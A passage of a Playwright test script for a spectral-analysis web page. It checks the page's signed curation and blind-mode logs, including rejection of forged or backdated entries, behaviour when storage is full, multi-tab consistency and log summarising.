    "review3 C: an old tab rewriting the old key loses nothing: the new log keeps every entry and takes the old tab's new one once",
    [
      before.every((e) => after.some((a) => JSON.stringify(a) === JSON.stringify(e))),
      after.filter((e) => e.model === "written by an old tab").length,
      after.filter((e) => e.how === "locked").length,
      after.some((e) => /sample excluded after test results were seen/.test(e.how)),
    ],
    [true, 1, 1, true],
  );
  await context.close();
  const migrateContext = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  await migrateContext.addInitScript(() => {
    if (!localStorage.getItem("patworks-online:beer:exposures")) {
      localStorage.setItem("patworks-online:beer:exposures", JSON.stringify({ audit: true, blind: true, revealed: true, exposures: [{ at: "2026-11-01T10:00:00.000Z", how: "locked", model: "from the live page", key: "live|1" }] }));
    }
  });
  const migrated = await migrateContext.newPage();
  await ready(migrated, `${origin}/?lv=4`);
  await migrated.selectOption("#lv", "5");
  check(
    "review3 C: on its first start the page moves the live page's log to its own key",
    [(await blindLines(migrated)).some((t) => /^from the live page: locked/.test(t)), (await storedV2(migrated, "exposures")).exposures.some((e) => e.model === "from the live page" && !e.imported)],
    [true, true],
  );
  await migrateContext.close();
}
// D: entries a file brings back from this same browser are its own again. (Blind at each start, so that opening the file shows nothing: Lock has taken that out of the address.)
{
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const tab = await context.newPage();
  tab.on("pageerror", (error) => errors.push(`review3 D: ${error.message}`));
  await ready(tab, `${origin}/?lv=4&blind=1`);
  await tab.locator("#reveal").click();
  await tab.selectOption("#lv", "6");
  const kept = await saveFrom(tab);
  await tab.evaluate(() => localStorage.removeItem("patworks-online:beer:logs:v4"));
  await tab.goto(`${origin}/?lv=4&blind=1`);
  await tab.waitForFunction(() => globalThis.patworksPage && document.getElementById("tile-rmsecv").textContent !== "–");
  await idle(tab);
  await openIn(tab, "kept.json", kept);
  check(
    "review3 D: after the stored log was lost, opening this browser's own file restores its entries as its own",
    (await storedV2(tab, "exposures")).exposures.filter((e) => /6 LV/.test(e.model)).map((e) => [e.how, e.imported ?? "own"]),
    [["seen after locking", "own"]],
  );
  await tab.evaluate(() => localStorage.clear());
  await tab.goto(`${origin}/?lv=4&blind=1`);
  await tab.waitForFunction(() => globalThis.patworksPage && document.getElementById("tile-rmsecv").textContent !== "–");
  await idle(tab);
  await openIn(tab, "kept.json", kept);
  check(
    "review3 D: after storage was cleared (a new browser id) they come back marked as recorded elsewhere or before the reset",
    (await blindLines(tab)).filter((t) => /6 LV/.test(t)).every((t) => /from kept\.json; recorded by another browser, or by this one before its storage was cleared/.test(t)),
    true,
  );
  await context.close();
}
// E, F: an id over 300 characters is not excluded unlogged; a long id in the status wraps.
{
  const context = await browser.newContext({ ...devices["iPad (gen 7) landscape"] });
  const tab = await context.newPage();
  tab.on("pageerror", (error) => errors.push(`review3 E: ${error.message}`));
  await ready(tab, `${origin}/?lv=4`);
  const [example3] = await Promise.all([tab.waitForEvent("download"), tab.locator("#script-example").tap()]);
  const rows3 = (await readFile(await example3.path(), "utf8")).trim().split("\n").map((line) => line.split(","));
  rows3[1][0] = "Y".repeat(301);
  rows3[2][0] = "W".repeat(250);
  await tab.setInputFiles("#spectra-open", { name: "very-long-ids.csv", mimeType: "text/csv", buffer: Buffer.from(rows3.map((cells) => cells.join(",")).join("\n")) });
  await tab.waitForFunction(() => /^Opened very-long-ids\.csv/.test(document.getElementById("file-status").textContent), null, { timeout: 30000 });
  await idle(tab);
  await tab.locator("#curation-form-panel summary").tap();
  await tab.selectOption("#exclude-id", "Y".repeat(301));
  await tab.locator("#exclude-id-button").tap();
  await idle(tab);
  check(
    "review3 E: an id of 301 characters is refused, not excluded without a log entry",
    [await excludedNow(tab), /its id has 301 characters, and the curation log records ids of at most 300/.test(await tab.textContent("#curation-status")), await tab.locator("#curation-log li").count()],
    [[], true, 0],
  );
  await tab.selectOption("#exclude-id", "W".repeat(250));
  await tab.locator("#exclude-id-button").tap();
  await idle(tab);
  check("review3 F: a 250-character id excluded: the status wraps, the page stays 1080 px wide", [(await excludedNow(tab)).length, await tab.evaluate(() => document.documentElement.scrollWidth)], [1, 1080]);
  await context.close();
}
{
  const readme = readFileSync(join(root, "README.md"), "utf8");
  check(
    "review3 F: the README's export note says which cells get the apostrophe and how to undo it, and no longer sends exports to fromCSV",
    [/strip a leading apostrophe/.test(readme), /remove\nthe first character of a text cell only where it is an apostrophe followed by\n`=`, `\+`, `-`, `@`, a tab, a carriage return or another apostrophe/.test(readme), /`pw\.datasets\.fromCSV`\nreads spectra and cannot read them/.test(readme)],
    [false, true, true],
  );
  const moves = /A result can still move the buttons[^]*?\n\n(- [^]*?)\n\n/.exec(readme) ?? ["", ""];
  check(
    "the README says that a result can still move the buttons that exclude, what to do, and names the selected sample, the preprocessing, the blind-mode log and a full storage among the cases, not as a complete list",
    [/wait for the result/.test(moves[0]), /not a complete\s+list/.test(moves[0]), ...[/a sample is selected/, /preprocessing/, /number of entries/, /201st entry/, /storage is full/].map((named) => named.test(moves[1]))],
    Array(7).fill(true),
  );
}

// ------------------------------------------------------------------
// Fourth review of curation (each of these failed on 6fd4c0b).
// 1, 2: own entries are signed; an edited or forged entry is a copied one and steers nothing.
{
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const tab = await context.newPage();
  tab.on("pageerror", (error) => errors.push(`review4 1: ${error.message}`));
  await ready(tab, `${origin}/?lv=4&blind=1`);
  await tab.locator("#reveal").click();
  await exclude2(tab, "C7", "after the lock");
  const own = await saveFrom(tab);
  const sample = own.curation.log[0];
  const macOk = await tab.evaluate(async (entry) => {
    const hex = localStorage.getItem("patworks-online:secret");
    const key = await crypto.subtle.importKey("raw", Uint8Array.from(hex.match(/../g), (h) => parseInt(h, 16)), { name: "HMAC", hash: "SHA-256" }, false, ["sign"]);
    const text = JSON.stringify(["curation", "beer", entry.at, entry.seq ?? null, entry.action, entry.id ?? null, entry.range ?? null, entry.reason, entry.testSeen, entry.file ?? null, null, null, null]);
    const mac = new Uint8Array(await crypto.subtle.sign("HMAC", key, new TextEncoder().encode(text)));
    return Array.from(mac, (b) => b.toString(16).padStart(2, "0")).join("") === entry.mac;
  }, sample);
  check("review4 1: an own entry carries an HMAC-SHA256 under this browser's secret (as WebCrypto computes it), and the secret is in no file", [macOk, JSON.stringify(own).includes(await tab.evaluate(() => localStorage.getItem("patworks-online:secret")))], [true, false]);
  const forged = structuredClone(own);
  const early = new Date(Date.parse(sample.at) - 3600e3).toISOString();
  // An exclusion of C9 dressed as this browser's own, backdated, before the reveal; and an own-looking blind entry with an absurd sequence number.
  forged.curation.log.push({ ...sample, id: "C9", reason: "decided before unblinding", testSeen: false, at: early, seq: Number.MAX_SAFE_INTEGER });
  forged.blind.exposures.push({ ...forged.blind.exposures[0], how: "seen after locking", model: "SNV, 400–2250 nm, 5 LV, venetian blinds (5 folds), without C7", key: "snv|400|2250|venetian|5||5|forged", seq: Number.MAX_SAFE_INTEGER });
  await openIn(tab, "forged-own.json", forged);
  const afterForged = await storedOf(tab, "curation");
  const freshTab = await context.newPage();
  await ready(freshTab, `${origin}/?lv=4`);
  check(
    "review4 1: an edited copy of this browser's own file cannot add an exclusion: the forged entry is copied (marked) and drives nothing",
    [
      afterForged.log.filter((e) => e.id === "C9").map((e) => [e.imported, e.testSeen]),
      await excludedNow(freshTab),
      (await curationLines(tab)).some((t) => /^C9 excluded \(“decided before unblinding”\).*from forged-own\.json; recorded by another browser/.test(t)),
    ],
    [[["forged-own.json", false]], ["C7"], true],
  );
  await freshTab.close();
  for (const lv of ["5", "6", "5"]) await tab.selectOption("#lv", lv);
  const ownViews = (await storedOf(tab, "exposures")).exposures.filter((e) => !e.imported && /seen after locking/.test(e.how)).map((e) => /(\d+) LV/.exec(e.model)[1]);
  check(
    "review4 2: a forged sequence number orders nothing: every later view is logged as this browser's own, in order",
    [ownViews.slice(-3), (await storedOf(tab, "exposures")).exposures.filter((e) => !e.imported).every((e) => Number.isSafeInteger(e.seq ?? 0) && (e.seq ?? 0) < Number.MAX_SAFE_INTEGER)],
    [["5", "6", "5"], true],
  );
  await context.close();
}
// Copied entries never make this browser's views "after locking" (it never locked).
{
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const colleagueContext2 = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const colleague2 = await colleagueContext2.newPage();
  await ready(colleague2, `${origin}/?lv=4&blind=1`);
  await colleague2.locator("#reveal").click();
  const theirs = await saveFrom(colleague2);
  await colleagueContext2.close();
  const tab = await context.newPage();
  await ready(tab, `${origin}/?lv=4`);
  await openIn(tab, "colleagues-lock.json", { ...theirs, blind: { ...theirs.blind, blind: false, revealed: false } });
  await tab.selectOption("#lv", "6");
  check(
    "review4: a colleague's copied 'locked' does not make this browser's own views 'seen after locking'",
    (await storedOf(tab, "exposures")).exposures.filter((e) => !e.imported).map((e) => e.how),
    ["shown by opening a saved analysis", "seen without locking"],
  );
  await context.close();
}
// 3: one write per decision: a refused decision leaves nothing for another tab to copy.
{
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const tabOne = await context.newPage();
  const tabTwo = await context.newPage();
  await ready(tabOne, `${origin}/?lv=4&blind=1`);
  await tabOne.locator("#reveal").click();
  await ready(tabTwo, `${origin}/?lv=4`);
  await fillStorage(tabOne, 200);
  await exclude2(tabOne, "C7");
  await tabTwo.waitForTimeout(1000);
  await freeStorage(tabOne);
  await tabTwo.selectOption("#lv", "5");
  await tabOne.waitForTimeout(500);
  const stored3 = await storedOf(tabOne, "exposures");
  check(
    "review4 3: an exclusion refused in one tab leaves no blind-mode entry behind, also with another tab open",
    [/C7 was not excluded/.test(await tabOne.textContent("#curation-status")), stored3.exposures.some((e) => /sample excluded/.test(e.how)), stored3.curation.length],
    [true, false, 0],
  );
  await context.close();
}
// 4: a file refused for want of storage changes nothing in storage (not blind mode either).
{
  const blindFileContext = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const maker = await blindFileContext.newPage();
  await ready(maker, `${origin}/?lv=4&blind=1`);
  const blindFile = await saveFrom(maker);
  await blindFileContext.close();
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const tab = await context.newPage();
  await ready(tab, `${origin}/?lv=4`);
  await tab.selectOption("#lv", "5");
  const before4 = await tab.evaluate(() => localStorage.getItem("patworks-online:beer:logs:v4"));
  await fillStorage(tab);
  const status4 = await openIn(tab, "blind-file.json", { ...blindFile, blind: { ...blindFile.blind, exposures: [...blindFile.blind.exposures, { at: new Date().toISOString(), how: "locked", model: "a colleague's lock", key: "c|1" }] } });
  const after4 = await tab.evaluate(() => localStorage.getItem("patworks-online:beer:logs:v4"));
  await freeStorage(tab);
  await tab.reload();
  await tab.waitForFunction(() => globalThis.patworksPage && document.getElementById("tile-rmsecv").textContent !== "–");
  await idle(tab);
  check(
    "review4 4: a saved analysis refused because storage is full leaves storage as it was: blind mode stays off",
    [/^blind-file\.json (\([\d.]+ [kM]B\) )?was not opened: (this browser's storage is full|its log entries would need [\d.]+ [kM]B more of this browser's storage for this site)/.test(status4), after4 === before4, await tab.isChecked("#blind"), await tab.textContent("#tile-rmsep")],
    [true, true, false, "0.792"],
  );
  await context.close();
}
// 5: copied entries have a budget (more needs a yes); they can be removed; the logs can be summarised after saving.
{
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const tab = await context.newPage();
  tab.on("pageerror", (error) => errors.push(`review4 5: ${error.message}`));
  await ready(tab, `${origin}/?lv=4&blind=1`);
  await tab.locator("#reveal").click();
  await exclude2(tab, "C7", "own");
  const base = await saveFrom(tab);
  const copiedEntries = (count, tag) =>
    Array.from({ length: count }, (_, i) => ({ at: new Date(Date.UTC(2026, 0, 1) + i * 1000).toISOString(), how: "seen after locking", model: `${tag} ${i} ${"m".repeat(180)}`, key: `${tag}${i}` }));
  const tooMuch = { ...base, blind: { ...base.blind, exposures: [...base.blind.exposures, ...copiedEntries(2500, "big")] } };
  const tooMuchStatus = await openIn(tab, "too-much.json", tooMuch, { answer: false });
  check(
    "review4 5: a file whose copied entries would pass this study's budget needs a yes; declined, it is not opened and nothing changes",
    [/^too-much\.json was not opened: its copied log entries would take \d+ kB of this browser's storage for beer, more than the 1000 kB kept without asking, and that was declined\. Open it again and accept/.test(tooMuchStatus), (await storedOf(tab, "exposures")).exposures.filter((e) => e.imported).length],
    [true, 0],
  );
  const some = { ...base, blind: { ...base.blind, exposures: [...base.blind.exposures, ...copiedEntries(1003, "some")] } };
  await openIn(tab, "some.json", some);
  const otherTab = await context.newPage();
  await ready(otherTab, `${origin}/?lv=4`);
  check("review4 5: within the budget the file's 1003 entries are taken", (await storedOf(tab, "exposures")).exposures.filter((e) => e.imported === "some.json").length, 1003);
  await tab.locator("#remove-copied").click();
  await answer(tab, true);
  await otherTab.selectOption("#lv", "6"); // the other tab, which held the copied entries, writes
  await tab.waitForTimeout(500);
  const afterRemove = await storedOf(tab, "exposures");
  check(
    "review4 5: Remove copied entries takes them out of storage for good (another tab does not write them back); own entries stay",
    [afterRemove.exposures.filter((e) => e.imported).length, afterRemove.exposures.some((e) => e.how === "locked"), afterRemove.curation.some((e) => e.id === "C7"), afterRemove.generation >= 1],
    [0, true, true, true],
  );
  await otherTab.close();
  // Enough own entries that a summary frees room.
  for (const lv of ["2", "3", "5", "6", "7", "8", "9", "4"]) await tab.selectOption("#lv", lv);
  // The storage warning: how much the logs take, and remedies that free this page's own storage.
  await fillStorage(tab);
  await exclude2(tab, "C9");
  const warning5 = await tab.textContent("#storage-warning");
  check(
    "review5 7: the storage warning says what this study's logs take, offers to summarise them after saving, and no remedy outside this page",
    [/this study's logs \d+ kB/.test(warning5), /Nothing was lost: what could not be stored was refused/.test(warning5), await tab.locator("#storage-warning button", { hasText: "Save analysis, then summarise" }).count(), /other sites/.test(warning5)],
    [true, true, 1, false],
  );
  // The file is saved after the answer (in the study's lock, from the latest log).
  const kept5Saved = tab.waitForEvent("download");
  await tab.locator("#storage-warning button", { hasText: "Save analysis, then summarise" }).click();
  await answer(tab, true);
  const kept5 = await kept5Saved;
  const keptJson = JSON.parse(await readFile(await kept5.path(), "utf8"));
  const summarised = await storedOf(tab, "exposures");
  check(
    "review5 3: summarising after saving keeps what is excluded and the lock, in one signed summary per log, while storage is still full",
    [
      await excludedNow(tab),
      summarised.curation.filter((e) => !e.imported).map((e) => [e.action, e.excluded?.map((x) => x.id)]),
      summarised.exposures.filter((e) => !e.imported).map((e) => e.key.split("|").slice(0, 2).join("|")),
      keptJson.curation.log.filter((e) => e.id === "C7").length >= 1,
    ],
    [["C7"], [["summary", ["C7"]]], ["summary|locked"], true],
  );
  await freeStorage(tab);
  await tab.selectOption("#lv", "5");
  check(
    "review5 3: after the summary, later views are still 'seen after locking' (the lock is in the summary)",
    (await storedOf(tab, "exposures")).exposures.filter((e) => !e.imported && /5 LV/.test(e.model)).map((e) => e.how),
    ["seen after locking"],
  );
  await openIn(tab, "kept-before-summary.json", keptJson);
  const reopened5 = await storedOf(tab, "exposures");
  check(
    "review5 3: opening the saved file afterwards does not bring back what the summary covers, nor apply it twice",
    [await excludedNow(tab), reopened5.curation.filter((e) => !e.imported && e.action !== "summary").length, reopened5.exposures.filter((e) => !e.imported && e.how === "locked").length],
    [["C7"], 0, 0],
  );
  await context.close();
}
// 6: long logs: the latest entries are drawn, the rest on demand; an interaction stays quick.
{
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const tab = await context.newPage();
  await tab.goto(`${origin}/sw.js`);
  await tab.evaluate(() => {
    const exposures = Array.from({ length: 5000 }, (_, i) => ({ at: new Date(Date.UTC(2026, 0, 1) + i * 1000).toISOString(), seq: Date.UTC(2026, 0, 1) + i * 1000, how: "seen after locking", model: `model ${i}`, key: `k${i}` }));
    const curation = Array.from({ length: 5000 }, (_, i) => ({ at: new Date(Date.UTC(2026, 0, 1) + i * 1000).toISOString(), seq: Date.UTC(2026, 0, 1) + i * 1000, action: i % 2 ? "restored" : "excluded", id: "C3", reason: "", testSeen: true }));
    localStorage.setItem("patworks-online:beer:logs:v4", JSON.stringify({ v: 3, generation: 0, audit: true, blind: false, revealed: false, exposures, curation }));
  });
  await ready(tab, `${origin}/?lv=4`);
  const start6 = Date.now();
  for (const lv of ["5", "6", "7", "8", "9"]) await tab.selectOption("#lv", lv);
  const elapsed6 = Date.now() - start6;
  check(
    `review4 6: with 5000 entries in each log, only the latest 200 are drawn (the rest a page at a time), and five changes of LV take ${elapsed6} ms (under 6 s)`,
    [await tab.locator("#blind-status li").count(), await tab.locator("#curation-log li").count(), await tab.locator("#blind-earlier").count(), elapsed6 < 6000],
    [200, 200, 1, true],
  );
  await context.close();
}
// 7: any curation record makes the file version 2, so the live page refuses it instead of dropping the log.
{
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const tab = await context.newPage();
  await ready(tab, `${origin}/?lv=4`);
  await exclude2(tab, "C7");
  await tab.locator('#curation-list button[data-key="restore:C7"]').click();
  await idle(tab);
  const undone = await saveFrom(tab);
  check("review4 7: a file with a curation log but nothing excluded now is version 2", [undone.version, undone.curation.log.length, undone.settings.excluded.length], [2, 2, 0]);
  await context.close();
}

// ------------------------------------------------------------------
// Fifth review of curation (each of these failed on ad1372f).
// 1: the exclusions in use are always the replay of the log; opening a file logs exactly the difference.
{
  const userContext = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const user5 = await userContext.newPage();
  user5.on("pageerror", (error) => errors.push(`review5 1: ${error.message}`));
  await ready(user5, `${origin}/?lv=4`);
  await exclude2(user5, "C9", "mine");
  const first = await saveFrom(user5);
  const colleagueContext5 = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const colleague5 = await colleagueContext5.newPage();
  await ready(colleague5, `${origin}/?lv=4`);
  await openIn(colleague5, "first.json", first);
  await colleague5.locator('#curation-list button[data-key="restore:C9"]').click();
  await idle(colleague5);
  const second = await saveFrom(colleague5);
  await colleagueContext5.close();
  // The user's stored logs are gone (say, summarised elsewhere or lost); the file brings back the user's own C9 exclusion and the colleague's restore.
  await user5.evaluate(() => localStorage.removeItem("patworks-online:beer:logs:v4"));
  await user5.reload();
  await user5.waitForFunction(() => globalThis.patworksPage && document.getElementById("tile-rmsecv").textContent !== "–");
  await idle(user5);
  const secondStatus = await openIn(user5, "second.json", second);
  const afterOpen = await excludedNow(user5);
  await user5.reload();
  await user5.waitForFunction(() => globalThis.patworksPage && document.getElementById("tile-rmsecv").textContent !== "–");
  await idle(user5);
  check(
    "review5 1: a file with this browser's own exclusion and someone else's later restore ends restored, after a reload too, and the open says so",
    [afterOpen, await excludedNow(user5), /Opening it changed the curation, as logged: restored C9/.test(secondStatus), (await user5.evaluate(() => globalThis.patworksPage.invariant())).ok],
    [[], [], true, true],
  );
  await userContext.close();
}
// 2: a signature is bound to its study: an own entry from beer is a copied entry in another study's file.
{
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const tab = await context.newPage();
  tab.on("pageerror", (error) => errors.push(`review5 2: ${error.message}`));
  await ready(tab, `${origin}/?lv=4`);
  await exclude2(tab, "C9", "in beer");
  const beerFile = await saveFrom(tab);
  const [csv5] = await Promise.all([tab.waitForEvent("download"), tab.locator("#script-example").tap()]);
  const csvText5 = await readFile(await csv5.path(), "utf8");
  await tab.setInputFiles("#spectra-open", { name: "beer-copy.csv", mimeType: "text/csv", buffer: Buffer.from(csvText5) });
  await tab.waitForFunction(() => /^Opened beer-copy\.csv/.test(document.getElementById("file-status").textContent), null, { timeout: 30000 });
  await idle(tab);
  const csvFile = await saveFrom(tab);
  csvFile.curation = { log: [...(csvFile.curation?.log ?? []), ...beerFile.curation.log] };
  await openIn(tab, "beer-copy-edited.json", csvFile);
  const csvKey = (await tab.evaluate(() => globalThis.patworksPage.numbers())).key;
  const stored5 = await storedOf(tab, "curation", csvKey);
  check(
    "review5 2: beer's signed exclusion pasted into another study's file is copied there, and excludes nothing",
    [stored5.curation.filter((e) => e.id === "C9").map((e) => e.imported ?? "own"), await excludedNow(tab)],
    [["beer-copy-edited.json"], []],
  );
  await context.close();
}
// 4: a summary made in one tab keeps the entries another tab could not store.
{
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const tabA = await context.newPage();
  const tabB = await context.newPage();
  await ready(tabA, `${origin}/?lv=4&blind=1`);
  await tabA.locator("#reveal").click();
  for (const lv of ["5", "6", "7", "8", "9", "3", "2", "1", "10", "8"]) await tabA.selectOption("#lv", lv);
  await ready(tabB, `${origin}/?lv=4`);
  await fillStorage(tabA);
  await tabB.selectOption("#lv", "6"); // B shows 6 LV: its entry cannot be stored
  await exclude2(tabA, "C7"); // refused: A's warning offers the summary
  const saved5 = tabA.waitForEvent("download");
  await tabA.locator("#storage-warning button", { hasText: "Save analysis, then summarise" }).click();
  await answer(tabA, true);
  await saved5;
  await tabB.waitForTimeout(1000);
  // Room again: B's next write stores what it still holds.
  await freeStorage(tabA);
  await tabB.selectOption("#lv", "7");
  await tabB.waitForTimeout(500);
  check(
    "review5 4: tab B's view that could not be stored survives tab A's summary (B keeps it for the new generation and stores it once there is room)",
    (await storedOf(tabA, "exposures")).exposures.filter((e) => !e.imported && /6 LV/.test(e.model)).map((e) => e.how),
    ["seen after locking"],
  );
  await context.close();
}
// 5: no secret that cannot be stored; entries signed as stored, so they verify again.
{
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  await context.addInitScript(() => {
    const set = Storage.prototype.setItem;
    Storage.prototype.setItem = function (key, value) {
      if (key === "patworks-online:secret" && globalThis.blockSecret !== false) throw new DOMException("full", "QuotaExceededError");
      return set.call(this, key, value);
    };
  });
  const tab = await context.newPage();
  await ready(tab, `${origin}/?lv=4`);
  await exclude2(tab, "C7");
  check(
    "review5 5: when the secret cannot be stored, a decision is refused, never signed with a key no later page has",
    [await excludedNow(tab), /C7 was not excluded/.test(await tab.textContent("#curation-status")), await tab.evaluate(() => localStorage.getItem("patworks-online:secret"))],
    [[], true, null],
  );
  await context.close();
  const context2 = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const tab2 = await context2.newPage();
  await ready(tab2, `${origin}/?lv=4`);
  const plain = await saveFrom(tab2);
  plain.settings.excluded = [{ id: "C5", reason: "odd" }];
  await openIn(tab2, "a  file\u200b  name.json", plain); // two spaces and a zero-width space: cleaned before signing
  const withName = await saveFrom(tab2);
  await tab2.evaluate(() => localStorage.removeItem("patworks-online:beer:logs:v4"));
  await tab2.reload();
  await tab2.waitForFunction(() => globalThis.patworksPage && document.getElementById("tile-rmsecv").textContent !== "–");
  await idle(tab2);
  await openIn(tab2, "again.json", withName);
  check(
    "review5 5: an entry made by opening a file with an odd name verifies again when it comes back (signed as stored)",
    (await storedOf(tab2, "curation")).curation.filter((e) => e.id === "C5" && e.action === "excluded").map((e) => [e.file, e.imported ?? "own"]),
    [["a file name.json", "own"]],
  );
  await context2.close();
}
// 6: a refused file writes nothing at all, not even a secret.
{
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const tab = await context.newPage();
  await ready(tab, `${origin}/?lv=4`);
  const fileOf6 = await saveFrom(tab);
  const keysBefore = await tab.evaluate(() => Object.keys(localStorage).sort());
  fileOf6.curation = { log: [{ at: "not a time", action: "excluded", id: "C1" }] };
  const refused6 = await openIn(tab, "unreadable.json", fileOf6);
  check(
    "review5 6: a refused file leaves storage as it was (no secret made)",
    [/^unreadable\.json was not opened: its curation log holds an entry this page cannot read/.test(refused6), await tab.evaluate(() => Object.keys(localStorage).sort()), keysBefore.includes("patworks-online:secret")],
    [true, keysBefore, false],
  );
  await context.close();
}
// 7: a colleague's long genuine session opens in a fresh browser once accepted.
{
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const maker = await context.newPage();
  await ready(maker, `${origin}/?lv=4&blind=1`);
  await maker.locator("#reveal").click();
  await exclude2(maker, "C7", "long session");
  const longFile = await saveFrom(maker);
  longFile.blind.exposures.push(...Array.from({ length: 2500 }, (_, i) => ({ at: new Date(Date.UTC(2026, 0, 1) + i * 1000).toISOString(), how: "seen after locking", model: `view ${i} ${"m".repeat(180)}`, key: `v${i}` })));
  await context.close();
  const fresh = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const tab = await fresh.newPage();
  await ready(tab, `${origin}/?lv=4`);
  const status7 = await openIn(tab, "long-session.json", longFile, { answer: true });
  check("review5 7: in a fresh browser a long session over the budget opens once accepted", [/^Opened long-session\.json/.test(status7), await excludedNow(tab)], [true, ["C7"]]);
  await fresh.close();
}
// 8: 10,000 entries per log, paged back: an exclusion and a restore each well under a second.
{
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const tab = await context.newPage();
  await tab.goto(`${origin}/sw.js`);
  await tab.evaluate(() => {
    const t = (i) => new Date(Date.UTC(2026, 0, 1) + i * 1000).toISOString();
    const exposures = Array.from({ length: 10000 }, (_, i) => ({ at: t(i), seq: Date.UTC(2026, 0, 1) + i * 1000, how: "seen after locking", model: `model ${i}`, key: `k${i}` }));
    const curation = Array.from({ length: 10000 }, (_, i) => ({ at: t(i), seq: Date.UTC(2026, 0, 1) + i * 1000, action: i % 2 ? "restored" : "excluded", id: "C3", reason: "", testSeen: true }));
    localStorage.setItem("patworks-online:beer:logs:v4", JSON.stringify({ v: 3, generation: 0, audit: true, blind: false, revealed: false, exposures, curation }));
  });
  await ready(tab, `${origin}/?lv=4`);
  await tab.locator("#curation-log-panel summary").click();
  // Page back to the oldest entries of both logs.
  for (let k = 0; k < 3; k++) await tab.locator("#curation-earlier").click();
  for (let k = 0; k < 3; k++) await tab.locator("#blind-earlier").click();
  const timeIt = async (action) => {
    const start = Date.now();
    await action();
    return Date.now() - start;
  };
  const excludeTime = await timeIt(() => exclude2(tab, "C11"));
  const restoreTime = await timeIt(async () => {
    await tab.locator('#curation-list button[data-key="restore:C11"]').click();
    await idle(tab);
  });
  check(`review5 8: with 10,000 entries per log, paged back, an exclusion took ${excludeTime} ms and a restore ${restoreTime} ms (each under 1 s)`, [excludeTime < 1000, restoreTime < 1000], [true, true]);
  check(
    "review5 8: …the log shows a page of entries in full, each with its place in the whole",
    [await tab.locator("#curation-log li").count(), await tab.locator("#curation-log li").first().getAttribute("aria-setsize"), /^Entries \d+–\d+ of 10002\.$/.test(await tab.locator("#curation-log .log-pages .hint").textContent())],
    [200, "10002", true],
  );
  await context.close();
}

// ------------------------------------------------------------------
// Sixth review of curation (each of these failed on 71849f8).
const { createHmac } = await import("node:crypto");
/** Signed own entries for a browser whose secret is `secretHex` (as the page signs them). */
const signedLogs = (secretHex, count, studyKey = "beer") => {
  const sign = (array) => createHmac("sha256", Buffer.from(secretHex, "hex")).update(JSON.stringify(array)).digest("hex");
  const t0 = Date.UTC(2026, 0, 1);
  const exposures = Array.from({ length: count }, (_, i) => {
    const e = { at: new Date(t0 + i * 1000).toISOString(), seq: t0 + i * 1000, how: "seen after locking", model: `model ${i}`, key: `k${i}` };
    return { ...e, mac: sign(["exposure", studyKey, e.at, e.seq, e.how, e.model, e.key]) };
  });
  const curation = Array.from({ length: count }, (_, i) => {
    const e = { at: new Date(t0 + i * 1000).toISOString(), action: i % 2 ? "restored" : "excluded", reason: "", testSeen: true, seq: t0 + i * 1000, id: "C3" };
    return { ...e, mac: sign(["curation", studyKey, e.at, e.seq, e.action, e.id, null, e.reason, e.testSeen, null, null, null, null]) };
  });
  return { exposures, curation };
};
// 1, 2: a summary asks in the page, and writes only after the answer, in the study's lock, from the latest record.
{
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  await context.addInitScript(() => {
    window.confirm = () => {
      window.blockingDialogs = (window.blockingDialogs ?? 0) + 1;
      return true;
    };
  });
  const tabA = await context.newPage();
  const tabB = await context.newPage();
  await ready(tabA, `${origin}/?lv=4&blind=1`);
  await tabA.locator("#reveal").click();
  for (const lv of ["5", "6", "7", "8", "9", "3", "2", "1", "10", "8"]) await tabA.selectOption("#lv", lv);
  await ready(tabB, `${origin}/?lv=4`);
  await fillStorage(tabA);
  await exclude2(tabA, "C7");
  const saved6 = tabA.waitForEvent("download");
  await tabA.locator("#storage-warning button", { hasText: "Save analysis, then summarise" }).click();
  await tabA.locator("#ask[open]").waitFor();
  // While A's question is open, B frees some room and makes a decision.
  await freeStorage(tabB);
  await exclude2(tabB, "C9", "made in B meanwhile");
  await answer(tabA, true);
  await saved6;
  await tabB.waitForTimeout(800);
  const record6 = await storedOf(tabA, "curation");
  check(
    "review6 1, 2: a decision made in another tab while the summary question is open is kept (the summary reads the record after the answer, in the study's lock); no blocking dialog was used",
    [
      record6.curation.filter((e) => !e.imported && e.action === "summary").flatMap((e) => e.excluded.map((x) => x.id)),
      await excludedNow(tabA),
      await excludedNow(tabB),
      await tabA.evaluate(() => window.blockingDialogs ?? 0),
    ],
    [["C9"], ["C9"], ["C9"], 0],
  );
  await context.close();
}
// 3: a decision another tab makes while a file is being fitted: the opening tab ends on the replay of the log, refitted.
{
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const tabA = await context.newPage();
  const tabB = await context.newPage();
  await ready(tabA, `${origin}/?lv=4`);
  const fileA = await saveFrom(tabA);
  fileA.settings.excluded = [{ id: "C5", reason: "from the file" }];
  await ready(tabB, `${origin}/?lv=4`);
  const cdp = await context.newCDPSession(tabA);
  await cdp.send("Emulation.setCPUThrottlingRate", { rate: 20 });
